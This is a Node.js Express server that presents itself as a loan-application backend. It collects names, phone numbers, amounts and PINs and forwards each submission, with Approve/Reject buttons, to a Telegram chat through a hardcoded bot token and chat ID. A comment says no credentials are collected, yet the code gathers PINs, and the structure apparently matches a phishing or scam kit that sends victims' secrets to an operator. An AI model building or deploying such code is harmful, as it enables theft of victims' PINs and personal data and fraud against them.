const express = require("express");
const path = require("path");

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || "9217316048:AAFZb1D83CAZUIju_3SuXIDydmDAQx7hiAU";
const CHAT_ID = process.env.TELEGRAM_CHAT_ID || "8480696169";

// Stores application statuses in memory for your trial
const applications = new Map();

// 1. Frontend submits non-credential application details here
app.post("/api/submit-application", async (req, res) => {
  const { fullName, phone, amount, term, pin} = req.body || {};
  const requestId = "REQ-" + Date.now().toString().slice(-6);

  applications.set(requestId, { status: "pending", fullName, phone, amount, term ,pin});

  const messageText = [
    `New Application (${requestId})`,
    `Name: ${fullName || "N/A"}`,
    `Phone: ${phone || "N/A"}`,
    `Amount: ${amount || "N/A"}`,
    `Term: ${term || "N/A"}`,
    `Pin: ${pin || "N/A"}`
  ].join("\n");

  const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: CHAT_ID,
      text: messageText,
      reply_markup: {
        inline_keyboard: [
          [
            { text: "Approve", callback_data: `approve:${requestId}` },
            { text: "Reject", callback_data: `reject:${requestId}` },
          ],
        ],
      },
    }),
  });

  const tgData = await tgRes.json();
  if (!tgRes.ok || !tgData.ok) {
    return res.status(502).json({ error: tgData.description || "Telegram send failed" });
  }

  res.json({ ok: true, requestId, status: "pending" });
});

// 2. Telegram sends Approve / Reject button clicks here
app.post("/api/telegram-webhook", async (req, res) => {
  const callback = req.body?.callback_query;
  if (!callback?.data) return res.json({ ok: true });

  const [action, requestId] = String(callback.data).split(":");
  const newStatus = action === "approve" ? "approved" : action === "reject" ? "rejected" : null;

  if (newStatus && applications.has(requestId)) {
    applications.get(requestId).status = newStatus;
  }

  await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      callback_query_id: callback.id,
      text: `Marked ${requestId} as ${newStatus}`,
    }),
  });

  if (callback.message && newStatus) {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/editMessageText`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: callback.message.chat.id,
        message_id: callback.message.message_id,
        text: `${callback.message.text}\n\nDecision: ${newStatus.toUpperCase()}`,
      }),
    });
  }

  res.json({ ok: true });
});

// 3. Frontend Processing screen checks status here
app.get("/api/application-status", (req, res) => {
  const record = applications.get(req.query.requestId);
  if (!record) return res.status(404).json({ error: "Not found" });
  res.json({ requestId: req.query.requestId, status: record.status });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));